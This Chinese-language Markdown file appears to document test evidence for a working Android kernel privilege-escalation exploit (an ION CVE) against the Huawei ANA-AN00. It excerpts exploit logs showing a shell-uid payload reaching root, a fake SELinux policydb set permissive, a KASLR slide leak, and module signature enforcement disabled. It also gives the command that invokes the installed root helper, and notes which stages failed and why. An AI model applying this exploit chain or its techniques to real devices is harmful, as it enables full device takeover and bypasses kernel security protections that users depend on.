# 本机实测证据（ANA-AN00）

所有摘录都来自 `docs/logs/ion_cve-v*.txt`，每次运行对应一次**换名 push**（见 README
「构建」一节的警告）。日志里的 ANSI 颜色码已被剥离。

环境：`adb shell`（uid 2000，`u:r:shell:s0`，`enforce=1`）→ `LD_PRELOAD` 载荷 →
`EXPLOIT_ATTEMPTS=16`。

---

## 1. 完整链成功（`ion_cve-v14.txt`）

```
[+] preload supervisor pid=11310 attempts=16
[+] exploit attempt=1/16 pid=11312
[+] startup context pid=11312 uid=2000 euid=2000 gid=2000 egid=2000 attr=u:r:shell:s0 enforce=1
[+] startup limits pid=11312 NoNewPrivs=0 Seccomp=0 Seccomp_filters=0
[+] build config pid=11312 label=ana_kirin990_v5.10-43 slide=pselect main=exp64
[+] p0 profile pid=11312 phys_offset=0000000000000000 kernel_phys_load=00000000a8000000
    delta=00000000a8000000 slide_logger=ffffff80ab4888d0 bootid_dat
...
[*] rootsvc: ana gid-hook chain EMPTY (head=0000000000000000)
[*] fk3: worker go uid=0 gid=2000, forking relay
[*] rootsvc: relay_ready=0, installing sid=810
[*] rootsvc: sidtab discovered 53 leaf pages
[+] rootsvc: sidtab scan: shell=2044 shell_exec=1079 block=516 data_root=63 data=826
[+] rootsvc: hvc3 permissive live tsec=ffffffd60f55ab40 init=810
[+] rootsvc: service sid=810 installed (uid=0, relay+worker)
[*] rootsvc: worker stage=1 setresgid=0 errno=22 uid=0 gid=0
    (pre uid=0 gid=2000 res=0/0/0 gid=2000/2000/2000)
[*] rootsvc: arm=1 real_jar=ffffff801f101e00 orig_sec=ffffff813f27b680
[*] rootsvc: worker credentials committed sg=0(0) gr=0(0) recommit=1 uid=0 gid=0
```

判读要点：

- `startup context ... attr=u:r:shell:s0 enforce=1` —— 起点确实是无特权 shell 域。
- `build config ... label=ana_kirin990_v5.10-43` —— 确认跑的是 ANA 目标，不是 WLZ。
- `hvc3 permissive live` + `service sid=810 installed` —— 假 policydb 已生效，服务
  worker（uid 0）已就位。
- `worker credentials committed ... uid=0 gid=0` —— 两阶段 cred 交接完成。
- `setresgid=0 errno=22`：返回 0，`errno` 是上一次系统调用残留的 `EINVAL`，不是本次失败；
  `pre ... gid=2000` → 之后 `gid=0`，说明 gid 位确实翻过去了。

> ⚠️ 一处**未证实的归因**：早先版本把 `perm_ok=1` 放在 `svc_go=1` 之后，gid 位总拿不到；
> 重排后成功。日志里 `ana gid-hook chain EMPTY` 说明这条链上**没有 LSM 注册**，所以
> "`task_fix_setgid` 以 EPERM 否决"这个解释站不住。**事实**是重排修好了它，**机理**
> 尚未证实（更可能是 fake cred 的提交时序/竞态）。fops.c 里的注释是按当时的假设写的，
> 这里如实标注。

验收判据（不是日志，是命令）：

```
$ adb shell '/dev/.hagisk_dev/hu -c id'
uid=0(root) gid=0(root) groups=0(root) context=u:r:shell:s0
```

**`context` 必须仍是 `u:r:shell:s0`**。改域会触发 HKIP（见 LIMITS.md）。

---

## 2. KASLR slide（`ion_cve-v15.txt`，也是最后一次运行）

```
[*] slide: 3 site(s), 11 caller(s)
[*] slide site[0] worker_thread+0x590 count=10
[*] slide site[1] rcu_gp_kthread+0xb0 count=1
[*] slide site[2] rcu_gp_kthread+0xb40 count=2
[*] slide: best base=ffffffdbf4a80000 votes=96 support=3
[+] slide-kaslr-ok source=blocked_reason base=ffffffdbf4a80000 slide=0000001be4a80000
```

`support=3` = 三个 site 全部收敛到同一个 base。这条日志**之后进程就没了**（见 §5）。

---

## 3. 内核模块：签名闸门可以开，模块仍然装不进去

这是三段式实验，缺一不可。

### 3.1 父进程：闸门开成功，但能力不够（`ion_cve-v11.txt`）

```
[+] ksu: sig_enforce 1->0 modules_disabled=0 lockdown_head=0000000000000000 lsm=-
[*] ksu: finit_module(junk) rc=-1 errno=1
[-] ksu: finit_module(/data/local/tmp/ksu209_e.ko) rc=-1 errno=1
```

- `sig_enforce 1->0`：`0x3834858` 那个字节确实可写（`.data`，非 `__ro_after_init`）。
- `modules_disabled=0`、`lockdown_head=0`：没有第二条门闩。
- `errno=1 (EPERM)`：父进程还挂在 shell cred 上，`may_init_module()` 的
  `capable(CAP_SYS_MODULE)` 直接挡死——**这一步证明不了签名有没有问题**，当初误判过。

### 3.2 worker：签名闸门已开（`ion_cve-v12.txt`）

```
[+] ksu: sig_enforce 0->0 modules_disabled=0 lockdown_head=0000000000000000 lsm=-
[*] ksu(worker): uid=0 euid=0 CapEff:	000001ffffffffff
[*] ksu(worker): finit_module(junk) rc=-1 errno=8
[-] ksu(worker): finit_module(/data/local/tmp/ksu209_e.ko) rc=-1 errno=2
```

- `CapEff=000001ffffffffff`：worker 拿的是 `CAP_FULL_SET`，`may_init_module()` 过了。
- `junk.bin` → **`errno=8 (ENOEXEC)`**：走到"解析 ELF"才失败，说明**签名检查已被跳过**
  （若签名闸门仍关，这里会是 `-129 EKEYREJECTED`）。
- 真 `.ko` → **`errno=2 (ENOENT)`**：内核回的是"Unknown symbol"，不是签名错。

### 3.3 结论

签名不是障碍。真正挡死的是符号与钩子：

- `# CONFIG_KPROBES is not set`（IDB 里也没有 `register_kprobe`）→ KSU 的 arm64
  hook 后端没有载体。
- 换 5.10.209 的预编译 `.ko` → `Unknown symbol`：`kprobes` 与 SELinux 内部符号都不导出。

**"KernelSU 越狱模式（LKM）"在本机不可实现**，完整的否定推理见 LIMITS.md §1。

---

## 4. 线性映射别名探针（`ion_cve-v13.txt`）

```
[*] ksu(alias): kivo=ffffffddc5000000 memstart=0000000000000000
    img=ffffffddc7db51d2 alias=0000000000000000 ri=16 ra=-1 same=0
[*] ksu(alias): img="vermagic" ali=""
[-] ksu(alias): formula/read check failed, write skipped
```

- 读到了 `kimage_voffset` 与 `memstart_addr`（后者合法为 0：`__pa(_text)=0x80000` 与
  `kaslr_base - kivo` 自洽）。
- `alias=0` + `ra=-1`：**守卫写错了**，`memstart != 0` 的旧判断把整段跳过了，公式根本没跑。
  修好后 `alias` 应为 `0xffffffc002db51d2`。
- 这段的设计是**双重保险**：只有 alias 的读与镜像的读逐字节相同，才把**相同的字节**
  写回去——公式错也只能写到"本来就该是这内容"的地方。安全，但下一次带这个探针的运行
  在 slide 之后整机死掉（§5），所以**结论未取得**。

理论预期（未实测）：`mark_linear_text_alias_ro()`（`0x30d76c0`）把
`[_text, __init_begin)` 的线性别名重映射成 `PAGE_KERNEL_RO`，所以这个 alias **不可写**。
docs 里不把它当"已验证"。

---

## 5. 已知的"运行中断"

| 现象 | 日志 | 归因 |
|---|---|---|
| 进程在 slide 之后消失、无 panic 记录 | `ion_cve-v15.txt` | 带 `KSU_ALIAS` 的那次：设备需要长按电源重启；探针位置已按此调整 |
| `cfi stage failed step=4 errno=25` | 多轮 | 安全 miss（`misc.fops` 未被改），**重跑即可** |
| `pselect consumer still inflight` | 多轮 | 没写进去，机器还活着，重跑 |
| 整机 spin（看门狗不触发） | 多轮 | futex-PI 的固有代价，长按电源 |

`/sys/fs/pstore/console-ramoops-0` 在本机**可读**，是归因的主要来源（重启后仍在）。

---

## 6. 日志索引

`docs/logs/` 下 `ion_cve-v1.txt` … `ion_cve-v15.txt` 与 `build/ANA-AN00/bin/cve-v1.so`
… `cve-v15.so` 一一对应（v15 是最后一个能跑的版本，之后未再 push）。

| 文件 | 内容 |
|---|---|
| v1–v9 | 首次移植：偏移错、CFI 拒绝、permissive 顺序、gid 交接 |
| v10 | `KSU_LATE` 首次生效（`sig_enforce 1->0`） |
| v11 | 父进程 `finit_module` 全 EPERM（错误归因的一轮） |
| v12 | worker 侧 `finit_module`：`ENOEXEC` / `Unknown symbol`（决定性一轮） |
| v13 | 别名探针被错误守卫跳过 |
| v14 | **完整链成功**（本仓库的主证据） |
| v15 | 修守卫后重跑，slide 之后中断 |

---

## 7. 未完成的验证

如实记录，不要当成已通过：

- **浸泡**：上游记录的历史崩溃窗口（73/96/267/310/337/382/389/415s）在本机**未复跑**。
- **cgroup 逃逸**：`relay.c` 的 `cgroup_escape_self()` 未在 ANA-AN00 上验证。
- **别名可写性**：见 §4，结论缺失。
- **WLZ-AN00 目标**：本 fork 未回归。
